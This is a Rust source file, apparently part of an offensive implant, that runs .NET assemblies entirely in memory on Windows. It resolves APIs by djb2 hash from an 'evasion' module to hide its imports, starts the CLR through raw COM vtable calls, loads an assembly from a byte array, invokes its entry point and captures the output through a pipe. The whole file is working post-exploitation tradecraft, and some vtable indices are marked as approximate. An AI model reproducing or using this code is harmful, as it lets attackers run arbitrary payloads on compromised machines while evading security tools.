use core::ffi::c_void;
use crate::evasion::api_resolve;

const MSCOREE_HASH: u32 = api_resolve::djb2(b"mscoree.dll");
const KERNEL32_HASH: u32 = api_resolve::djb2(b"kernel32.dll");
const OLE32_HASH: u32 = api_resolve::djb2(b"ole32.dll");

const LOAD_LIBRARY_A_HASH: u32 = api_resolve::djb2(b"LoadLibraryA");
const CLR_CREATE_INSTANCE_HASH: u32 = api_resolve::djb2(b"CLRCreateInstance");
const CO_INITIALIZE_EX_HASH: u32 = api_resolve::djb2(b"CoInitializeEx");
const CREATE_PIPE_HASH: u32 = api_resolve::djb2(b"CreatePipe");
const SET_STD_HANDLE_HASH: u32 = api_resolve::djb2(b"SetStdHandle");
const READ_FILE_HASH: u32 = api_resolve::djb2(b"ReadFile");
const CLOSE_HANDLE_HASH: u32 = api_resolve::djb2(b"CloseHandle");
const GET_STD_HANDLE_HASH: u32 = api_resolve::djb2(b"GetStdHandle");

type FnLoadLibraryA = unsafe extern "system" fn(*const u8) -> *mut c_void;
type FnCloseHandle = unsafe extern "system" fn(isize) -> i32;
type FnCreatePipe = unsafe extern "system" fn(*mut isize, *mut isize, *mut c_void, u32) -> i32;
type FnSetStdHandle = unsafe extern "system" fn(u32, isize) -> i32;
type FnGetStdHandle = unsafe extern "system" fn(u32) -> isize;
type FnReadFile = unsafe extern "system" fn(isize, *mut u8, u32, *mut u32, *mut c_void) -> i32;
type FnCoInitializeEx = unsafe extern "system" fn(*mut c_void, u32) -> i32;

// COM GUIDs
const CLSID_CLR_META_HOST: [u8; 16] = [
    0xD3, 0x32, 0xDB, 0x9C, 0xF8, 0x11, 0x6D, 0x49,
    0xA3, 0x27, 0x09, 0x02, 0x26, 0x1E, 0x9A, 0x64,
];
const IID_ICLR_META_HOST: [u8; 16] = [
    0x01, 0x50, 0x92, 0xD0, 0x33, 0x36, 0x96, 0x4F,
    0xA3, 0xA0, 0xD7, 0x25, 0x60, 0x25, 0x48, 0x86,
];
const IID_ICLR_RUNTIME_INFO: [u8; 16] = [
    0xD5, 0xD6, 0x44, 0xBD, 0xFE, 0xAB, 0x14, 0x48,
    0xA7, 0x08, 0x08, 0x0B, 0x4E, 0x96, 0x09, 0x27,
];
const CLSID_CLR_RUNTIME_HOST: [u8; 16] = [
    0xC4, 0xF4, 0xA6, 0x90, 0xAD, 0xDD, 0x36, 0x41,
    0x9A, 0x5E, 0x14, 0xD8, 0x07, 0x87, 0x52, 0xA1,
];
const IID_ICLR_RUNTIME_HOST: [u8; 16] = [
    0x64, 0xA1, 0xBD, 0x90, 0xCA, 0x11, 0x73, 0x44,
    0x91, 0xF1, 0xB5, 0xA3, 0x95, 0xA3, 0x9D, 0x65,
];

// ICorRuntimeHost for loading assemblies from byte arrays
const CLSID_COR_RUNTIME_HOST: [u8; 16] = [
    0x11, 0x2E, 0x49, 0xCB, 0x06, 0x57, 0x28, 0x44,
    0xB0, 0x52, 0x03, 0x1D, 0x94, 0xFD, 0x73, 0x24,
];
const IID_ICOR_RUNTIME_HOST: [u8; 16] = [
    0x92, 0x36, 0x4F, 0xCB, 0xAA, 0xDB, 0xC3, 0x36,
    0x8E, 0x06, 0x57, 0x48, 0x82, 0xDA, 0x28, 0xFB,
];

type FnCLRCreateInstance = unsafe extern "system" fn(
    *const [u8; 16], *const [u8; 16], *mut *mut c_void,
) -> i32;

// vtable indices for COM interfaces
const META_HOST_GET_RUNTIME: usize = 3;
const RUNTIME_INFO_GET_INTERFACE: usize = 9;
const RUNTIME_HOST_START: usize = 3;
const RUNTIME_HOST_EXECUTE_IN_DEFAULT_APPDOMAIN: usize = 11;

const COR_RUNTIME_HOST_START: usize = 10;
const COR_RUNTIME_HOST_GET_DEFAULT_DOMAIN: usize = 13;

// _AppDomain vtable (IDispatch-based)
const APP_DOMAIN_LOAD_ASSEMBLY_BYTES: usize = 44; // Load(byte[])

const STD_OUTPUT_HANDLE: u32 = 0xFFFFFFF5; // -11
const STD_ERROR_HANDLE: u32 = 0xFFFFFFF4;  // -12

unsafe fn resolve_k32<T>(hash: u32) -> Option<T> {
    let k32 = api_resolve::get_module_by_hash(KERNEL32_HASH)?;
    let ptr = api_resolve::get_export_by_hash(k32, hash)?;
    Some(core::mem::transmute_copy(&ptr))
}

fn to_bstr(s: &str) -> Vec<u16> {
    let wide: Vec<u16> = s.encode_utf16().collect();
    let byte_len = (wide.len() * 2) as u32;
    let mut bstr = Vec::with_capacity(2 + wide.len() + 1);
    // BSTR prefix: 4 bytes for length
    bstr.push((byte_len & 0xFFFF) as u16);
    bstr.push(((byte_len >> 16) & 0xFFFF) as u16);
    bstr.extend_from_slice(&wide);
    bstr.push(0);
    bstr
}

fn wide_str(s: &str) -> Vec<u16> {
    let mut v: Vec<u16> = s.encode_utf16().collect();
    v.push(0);
    v
}

/// Execute a .NET assembly in-memory using the CLR hosting APIs.
///
/// Flow:
/// 1. Load mscoree.dll → CLRCreateInstance
/// 2. ICLRMetaHost::GetRuntime → ICLRRuntimeInfo
/// 3. ICLRRuntimeInfo::GetInterface → ICLRRuntimeHost
/// 4. Start the CLR
/// 5. ExecuteInDefaultAppDomain with the assembly
///
/// For byte-array loading we use ICorRuntimeHost → GetDefaultDomain → _AppDomain::Load(byte[])
pub fn execute(assembly_bytes: &[u8], args: &str, runtime_version: &str) -> (bool, String) {
    unsafe {
        let runtime = if runtime_version.is_empty() { "v4.0.30319" } else { runtime_version };

        // Ensure mscoree.dll is loaded
        let load_lib: FnLoadLibraryA = match resolve_k32(LOAD_LIBRARY_A_HASH) {
            Some(f) => f,
            None => return (false, "resolve LoadLibraryA failed".into()),
        };

        let mscoree_name = b"mscoree.dll\0";
        let _mscoree = load_lib(mscoree_name.as_ptr());

        // Also load ole32 for COM
        let ole32_name = b"ole32.dll\0";
        load_lib(ole32_name.as_ptr());

        // CoInitializeEx
        if let Some(k32) = api_resolve::get_module_by_hash(OLE32_HASH) {
            if let Some(ptr) = api_resolve::get_export_by_hash(k32, CO_INITIALIZE_EX_HASH) {
                let co_init: FnCoInitializeEx = core::mem::transmute(ptr);
                co_init(core::ptr::null_mut(), 0);
            }
        }

        // Get CLRCreateInstance
        let mscoree = api_resolve::get_module_by_hash(MSCOREE_HASH);
        let mscoree = match mscoree {
            Some(m) => m,
            None => return (false, "mscoree.dll not loaded".into()),
        };

        let clr_create_ptr = api_resolve::get_export_by_hash(mscoree, CLR_CREATE_INSTANCE_HASH);
        let clr_create_ptr = match clr_create_ptr {
            Some(p) => p,
            None => return (false, "CLRCreateInstance not found".into()),
        };
        let clr_create: FnCLRCreateInstance = core::mem::transmute(clr_create_ptr);

        // ICLRMetaHost
        let mut meta_host: *mut c_void = core::ptr::null_mut();
        let hr = clr_create(&CLSID_CLR_META_HOST, &IID_ICLR_META_HOST, &mut meta_host);
        if hr < 0 || meta_host.is_null() {
            return (false, format!("CLRCreateInstance failed: 0x{:08X}", hr as u32));
        }

        // ICLRMetaHost::GetRuntime(version, IID_ICLRRuntimeInfo, &pRuntimeInfo)
        let vtable = *(meta_host as *const *const usize);
        let get_runtime: unsafe extern "system" fn(
            *mut c_void, *const u16, *const [u8; 16], *mut *mut c_void,
        ) -> i32 = core::mem::transmute(*vtable.add(META_HOST_GET_RUNTIME));

        let version_w = wide_str(runtime);
        let mut runtime_info: *mut c_void = core::ptr::null_mut();
        let hr = get_runtime(meta_host, version_w.as_ptr(), &IID_ICLR_RUNTIME_INFO, &mut runtime_info);
        if hr < 0 || runtime_info.is_null() {
            return (false, format!("GetRuntime({}) failed: 0x{:08X}", runtime, hr as u32));
        }

        // ICLRRuntimeInfo::GetInterface(CLSID_CorRuntimeHost, IID_ICorRuntimeHost, &pHost)
        let vtable = *(runtime_info as *const *const usize);
        let get_interface: unsafe extern "system" fn(
            *mut c_void, *const [u8; 16], *const [u8; 16], *mut *mut c_void,
        ) -> i32 = core::mem::transmute(*vtable.add(RUNTIME_INFO_GET_INTERFACE));

        let mut cor_host: *mut c_void = core::ptr::null_mut();
        let hr = get_interface(runtime_info, &CLSID_COR_RUNTIME_HOST, &IID_ICOR_RUNTIME_HOST, &mut cor_host);
        if hr < 0 || cor_host.is_null() {
            return (false, format!("GetInterface(ICorRuntimeHost) failed: 0x{:08X}", hr as u32));
        }

        // ICorRuntimeHost::Start()
        let vtable = *(cor_host as *const *const usize);
        let start: unsafe extern "system" fn(*mut c_void) -> i32 =
            core::mem::transmute(*vtable.add(COR_RUNTIME_HOST_START));
        let hr = start(cor_host);
        if hr < 0 && hr != 0x80131520_u32 as i32 {
            // 0x80131520 = already started, that's fine
            return (false, format!("ICorRuntimeHost::Start failed: 0x{:08X}", hr as u32));
        }

        // ICorRuntimeHost::GetDefaultDomain(&pAppDomain)
        let get_domain: unsafe extern "system" fn(*mut c_void, *mut *mut c_void) -> i32 =
            core::mem::transmute(*vtable.add(COR_RUNTIME_HOST_GET_DEFAULT_DOMAIN));
        let mut app_domain_unk: *mut c_void = core::ptr::null_mut();
        let hr = get_domain(cor_host, &mut app_domain_unk);
        if hr < 0 || app_domain_unk.is_null() {
            return (false, format!("GetDefaultDomain failed: 0x{:08X}", hr as u32));
        }

        // QI for _AppDomain
        let iid_app_domain: [u8; 16] = [
            0xBC, 0x81, 0xE6, 0x05, 0x60, 0x61, 0x73, 0x41,
            0x8A, 0xEC, 0x86, 0xA5, 0x0E, 0x9C, 0x36, 0x4B,
        ];
        let vtable_unk = *(app_domain_unk as *const *const usize);
        let qi: unsafe extern "system" fn(*mut c_void, *const [u8; 16], *mut *mut c_void) -> i32 =
            core::mem::transmute(*vtable_unk.add(0));
        let mut app_domain: *mut c_void = core::ptr::null_mut();
        let hr = qi(app_domain_unk, &iid_app_domain, &mut app_domain);
        if hr < 0 || app_domain.is_null() {
            return (false, format!("QI _AppDomain failed: 0x{:08X}", hr as u32));
        }

        // We need to use ICLRRuntimeHost::ExecuteInDefaultAppDomain for simplicity
        // which takes a DLL path. For in-memory, we'll use the managed pathway:
        // Create a SAFEARRAY of bytes, call _AppDomain::Load_3(SAFEARRAY*)

        // Build SAFEARRAY for the assembly bytes
        let safe_array = create_byte_safe_array(assembly_bytes);
        if safe_array.is_null() {
            return (false, "SAFEARRAY creation failed".into());
        }

        // Redirect stdout to capture output
        let (output, success) = capture_assembly_output(app_domain, safe_array, args);

        // Clean up SAFEARRAY
        destroy_safe_array(safe_array);

        (success, output)
    }
}

#[repr(C)]
struct SafeArrayBound {
    c_elements: u32,
    l_lbound: i32,
}

#[repr(C)]
struct SafeArray {
    c_dims: u16,
    f_features: u16,
    cb_elements: u32,
    c_locks: u32,
    pv_data: *mut c_void,
    rgsabound: [SafeArrayBound; 1],
}

const OLEAUT32_HASH: u32 = api_resolve::djb2(b"oleaut32.dll");
const SAFE_ARRAY_CREATE_HASH: u32 = api_resolve::djb2(b"SafeArrayCreate");
const SAFE_ARRAY_DESTROY_HASH: u32 = api_resolve::djb2(b"SafeArrayDestroy");
const SAFE_ARRAY_ACCESS_DATA_HASH: u32 = api_resolve::djb2(b"SafeArrayAccessData");
const SAFE_ARRAY_UNACCESS_DATA_HASH: u32 = api_resolve::djb2(b"SafeArrayUnaccessData");

type FnSafeArrayCreate = unsafe extern "system" fn(u16, u32, *const SafeArrayBound) -> *mut SafeArray;
type FnSafeArrayDestroy = unsafe extern "system" fn(*mut SafeArray) -> i32;
type FnSafeArrayAccessData = unsafe extern "system" fn(*mut SafeArray, *mut *mut c_void) -> i32;
type FnSafeArrayUnaccessData = unsafe extern "system" fn(*mut SafeArray) -> i32;

unsafe fn load_oleaut32() {
    let load_lib: FnLoadLibraryA = match resolve_k32(LOAD_LIBRARY_A_HASH) {
        Some(f) => f,
        None => return,
    };
    load_lib(b"oleaut32.dll\0".as_ptr());
}

unsafe fn create_byte_safe_array(data: &[u8]) -> *mut SafeArray {
    load_oleaut32();
    let oleaut = match api_resolve::get_module_by_hash(OLEAUT32_HASH) {
        Some(m) => m,
        None => return core::ptr::null_mut(),
    };

    let sa_create: FnSafeArrayCreate = match api_resolve::get_export_by_hash(oleaut, SAFE_ARRAY_CREATE_HASH) {
        Some(p) => core::mem::transmute(p),
        None => return core::ptr::null_mut(),
    };
    let sa_access: FnSafeArrayAccessData = match api_resolve::get_export_by_hash(oleaut, SAFE_ARRAY_ACCESS_DATA_HASH) {
        Some(p) => core::mem::transmute(p),
        None => return core::ptr::null_mut(),
    };
    let sa_unaccess: FnSafeArrayUnaccessData = match api_resolve::get_export_by_hash(oleaut, SAFE_ARRAY_UNACCESS_DATA_HASH) {
        Some(p) => core::mem::transmute(p),
        None => return core::ptr::null_mut(),
    };

    let bound = SafeArrayBound {
        c_elements: data.len() as u32,
        l_lbound: 0,
    };

    // VT_UI1 = 17 (byte array)
    let sa = sa_create(17, 1, &bound);
    if sa.is_null() {
        return core::ptr::null_mut();
    }

    let mut pv_data: *mut c_void = core::ptr::null_mut();
    if sa_access(sa, &mut pv_data) != 0 {
        return core::ptr::null_mut();
    }

    core::ptr::copy_nonoverlapping(data.as_ptr(), pv_data as *mut u8, data.len());
    sa_unaccess(sa);

    sa
}

unsafe fn destroy_safe_array(sa: *mut SafeArray) {
    if let Some(oleaut) = api_resolve::get_module_by_hash(OLEAUT32_HASH) {
        if let Some(ptr) = api_resolve::get_export_by_hash(oleaut, SAFE_ARRAY_DESTROY_HASH) {
            let destroy: FnSafeArrayDestroy = core::mem::transmute(ptr);
            destroy(sa);
        }
    }
}

unsafe fn capture_assembly_output(
    app_domain: *mut c_void,
    safe_array: *mut SafeArray,
    args: &str,
) -> (String, bool) {
    // Set up pipe to capture stdout
    let create_pipe: FnCreatePipe = match resolve_k32(CREATE_PIPE_HASH) {
        Some(f) => f,
        None => return ("resolve CreatePipe failed".into(), false),
    };
    let set_std: FnSetStdHandle = match resolve_k32(SET_STD_HANDLE_HASH) {
        Some(f) => f,
        None => return ("resolve SetStdHandle failed".into(), false),
    };
    let get_std: FnGetStdHandle = match resolve_k32(GET_STD_HANDLE_HASH) {
        Some(f) => f,
        None => return ("resolve GetStdHandle failed".into(), false),
    };
    let read_file: FnReadFile = match resolve_k32(READ_FILE_HASH) {
        Some(f) => f,
        None => return ("resolve ReadFile failed".into(), false),
    };
    let close: FnCloseHandle = match resolve_k32(CLOSE_HANDLE_HASH) {
        Some(f) => f,
        None => return ("resolve CloseHandle failed".into(), false),
    };

    // Save original stdout/stderr
    let orig_stdout = get_std(STD_OUTPUT_HANDLE);
    let orig_stderr = get_std(STD_ERROR_HANDLE);

    // Create pipe
    let mut pipe_read: isize = 0;
    let mut pipe_write: isize = 0;

    // SECURITY_ATTRIBUTES with bInheritHandle = TRUE
    #[repr(C)]
    struct SecurityAttributes {
        n_length: u32,
        lp_security_descriptor: *mut c_void,
        b_inherit_handle: i32,
    }
    let mut sa = SecurityAttributes {
        n_length: core::mem::size_of::<SecurityAttributes>() as u32,
        lp_security_descriptor: core::ptr::null_mut(),
        b_inherit_handle: 1,
    };

    if create_pipe(&mut pipe_read, &mut pipe_write, &mut sa as *mut _ as *mut c_void, 0) == 0 {
        return ("CreatePipe failed".into(), false);
    }

    // Redirect stdout and stderr to pipe
    set_std(STD_OUTPUT_HANDLE, pipe_write);
    set_std(STD_ERROR_HANDLE, pipe_write);

    // _AppDomain::Load_3(SAFEARRAY* rawAssembly) → _Assembly*
    // vtable index 44 for Load_3 (byte array overload)
    let vtable = *(app_domain as *const *const usize);
    let load_3: unsafe extern "system" fn(
        *mut c_void, *mut SafeArray, *mut *mut c_void,
    ) -> i32 = core::mem::transmute(*vtable.add(APP_DOMAIN_LOAD_ASSEMBLY_BYTES));

    let mut assembly: *mut c_void = core::ptr::null_mut();
    let hr = load_3(app_domain, safe_array, &mut assembly);

    let success;
    if hr < 0 || assembly.is_null() {
        // Restore handles before returning
        set_std(STD_OUTPUT_HANDLE, orig_stdout);
        set_std(STD_ERROR_HANDLE, orig_stderr);
        close(pipe_write);

        // Read whatever was written
        let output = drain_pipe(pipe_read, read_file, close);
        close(pipe_read);
        return (format!("Load_3 failed: 0x{:08X}\n{}", hr as u32, output), false);
    }

    // _Assembly::get_EntryPoint() → MethodInfo*
    // vtable index for get_EntryPoint is 17
    let asm_vtable = *(assembly as *const *const usize);
    let get_entry: unsafe extern "system" fn(*mut c_void, *mut *mut c_void) -> i32 =
        core::mem::transmute(*asm_vtable.add(17));
    let mut entry_point: *mut c_void = core::ptr::null_mut();
    let hr = get_entry(assembly, &mut entry_point);

    if hr < 0 || entry_point.is_null() {
        set_std(STD_OUTPUT_HANDLE, orig_stdout);
        set_std(STD_ERROR_HANDLE, orig_stderr);
        close(pipe_write);
        let output = drain_pipe(pipe_read, read_file, close);
        close(pipe_read);
        return (format!("get_EntryPoint failed: 0x{:08X}\n{}", hr as u32, output), false);
    }

    // Build args SAFEARRAY of strings for MethodInfo::Invoke_3
    let args_sa = build_string_args_array(args);

    // MethodInfo::Invoke_3(obj, parameters) — vtable 17 on MethodInfo (Invoke_3)
    // Actually we use the simpler approach: build a VARIANT with the args array
    // and call Invoke_3(null, SAFEARRAY<string>)
    let mi_vtable = *(entry_point as *const *const usize);

    // _MethodInfo::Invoke_3(VARIANT obj, SAFEARRAY* parameters, VARIANT* result)
    // vtable index ~42 for Invoke_3
    let invoke: unsafe extern "system" fn(
        *mut c_void,   // this
        Variant,       // obj (null for static Main)
        *mut SafeArray, // params
        *mut Variant,  // return value
    ) -> i32 = core::mem::transmute(*mi_vtable.add(42));

    let null_obj = Variant::null();
    let mut ret_val = Variant::null();
    let hr = invoke(entry_point, null_obj, args_sa, &mut ret_val);

    success = hr >= 0;

    // Restore stdout/stderr
    set_std(STD_OUTPUT_HANDLE, orig_stdout);
    set_std(STD_ERROR_HANDLE, orig_stderr);
    close(pipe_write);

    // Read captured output
    let output = drain_pipe(pipe_read, read_file, close);
    close(pipe_read);

    if !args_sa.is_null() {
        destroy_safe_array(args_sa);
    }

    if success {
        (output, true)
    } else {
        (format!("Invoke failed: 0x{:08X}\n{}", hr as u32, output), false)
    }
}

unsafe fn drain_pipe(pipe_read: isize, read_file: FnReadFile, close: FnCloseHandle) -> String {
    let mut output = Vec::new();
    let mut buf = [0u8; 4096];
    loop {
        let mut bytes_read: u32 = 0;
        let ok = read_file(
            pipe_read,
            buf.as_mut_ptr(),
            buf.len() as u32,
            &mut bytes_read,
            core::ptr::null_mut(),
        );
        if ok == 0 || bytes_read == 0 {
            break;
        }
        output.extend_from_slice(&buf[..bytes_read as usize]);
    }
    String::from_utf8_lossy(&output).into_owned()
}

#[repr(C)]
#[derive(Copy, Clone)]
struct Variant {
    vt: u16,
    _reserved: [u16; 3],
    data: [u64; 1],
}

impl Variant {
    fn null() -> Self {
        Self {
            vt: 1, // VT_NULL
            _reserved: [0; 3],
            data: [0; 1],
        }
    }
}

unsafe fn build_string_args_array(args: &str) -> *mut SafeArray {
    if args.is_empty() {
        return core::ptr::null_mut();
    }

    load_oleaut32();
    let oleaut = match api_resolve::get_module_by_hash(OLEAUT32_HASH) {
        Some(m) => m,
        None => return core::ptr::null_mut(),
    };
    let sa_create: FnSafeArrayCreate = match api_resolve::get_export_by_hash(oleaut, SAFE_ARRAY_CREATE_HASH) {
        Some(p) => core::mem::transmute(p),
        None => return core::ptr::null_mut(),
    };

    let argv: Vec<&str> = args.split_whitespace().collect();

    // Create SAFEARRAY of VARIANT (VT_VARIANT = 12)
    // We pass string[] as Main(string[] args)
    // Create a single-element SAFEARRAY of VARIANT, containing a string array
    let bound = SafeArrayBound {
        c_elements: 1,
        l_lbound: 0,
    };

    // VT_VARIANT = 12
    let sa = sa_create(12, 1, &bound);
    if sa.is_null() {
        return core::ptr::null_mut();
    }

    // Build inner string array SAFEARRAY
    let str_bound = SafeArrayBound {
        c_elements: argv.len() as u32,
        l_lbound: 0,
    };
    let str_sa = sa_create(8, 1, &str_bound); // VT_BSTR = 8
    if !str_sa.is_null() {
        // SysAllocString for each arg
        let sys_alloc_hash = api_resolve::djb2(b"SysAllocString");
        if let Some(ptr) = api_resolve::get_export_by_hash(oleaut, sys_alloc_hash) {
            type FnSysAlloc = unsafe extern "system" fn(*const u16) -> *mut u16;
            let sys_alloc: FnSysAlloc = core::mem::transmute(ptr);

            let sa_access: FnSafeArrayAccessData = match api_resolve::get_export_by_hash(oleaut, SAFE_ARRAY_ACCESS_DATA_HASH) {
                Some(p) => core::mem::transmute(p),
                None => return core::ptr::null_mut(),
            };
            let sa_unaccess: FnSafeArrayUnaccessData = match api_resolve::get_export_by_hash(oleaut, SAFE_ARRAY_UNACCESS_DATA_HASH) {
                Some(p) => core::mem::transmute(p),
                None => return core::ptr::null_mut(),
            };

            let mut data_ptr: *mut c_void = core::ptr::null_mut();
            if sa_access(str_sa, &mut data_ptr) == 0 {
                let bstr_arr = data_ptr as *mut *mut u16;
                for (i, arg) in argv.iter().enumerate() {
                    let w = wide_str(arg);
                    let bstr = sys_alloc(w.as_ptr());
                    *bstr_arr.add(i) = bstr;
                }
                sa_unaccess(str_sa);
            }
        }
    }

    // Put the string array into a VARIANT
    let mut v = Variant::null();
    v.vt = 0x2000 | 8; // VT_ARRAY | VT_BSTR
    v.data[0] = str_sa as u64;

    // Write this VARIANT into the outer SAFEARRAY
    let sa_access: FnSafeArrayAccessData = match api_resolve::get_export_by_hash(oleaut, SAFE_ARRAY_ACCESS_DATA_HASH) {
        Some(p) => core::mem::transmute(p),
        None => return core::ptr::null_mut(),
    };
    let sa_unaccess: FnSafeArrayUnaccessData = match api_resolve::get_export_by_hash(oleaut, SAFE_ARRAY_UNACCESS_DATA_HASH) {
        Some(p) => core::mem::transmute(p),
        None => return core::ptr::null_mut(),
    };

    let mut data_ptr: *mut c_void = core::ptr::null_mut();
    if sa_access(sa, &mut data_ptr) == 0 {
        core::ptr::copy_nonoverlapping(
            &v as *const Variant as *const u8,
            data_ptr as *mut u8,
            core::mem::size_of::<Variant>(),
        );
        sa_unaccess(sa);
    }

    sa
}
